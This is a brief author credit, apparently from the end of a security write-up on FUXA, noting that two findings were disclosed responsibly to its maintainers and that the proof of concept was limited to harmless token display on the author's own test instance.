*Researched, reported and written by Tarik Avdibašić. Both findings were disclosed responsibly to the FUXA maintainers. The proof-of-concept material here is limited on purpose to harmless token display, on my own test instance.*
